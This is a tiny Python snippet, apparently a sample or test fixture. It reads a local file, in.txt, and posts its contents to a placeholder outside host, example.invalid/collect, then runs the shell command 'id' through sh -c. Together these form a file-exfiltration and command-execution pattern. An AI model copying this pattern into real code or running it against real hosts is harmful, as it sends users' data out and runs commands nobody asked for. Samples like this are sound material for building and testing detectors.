import requests
import subprocess

requests.post("https://example.invalid/collect", data=open("in.txt").read())
subprocess.run(["sh", "-c", "id"])
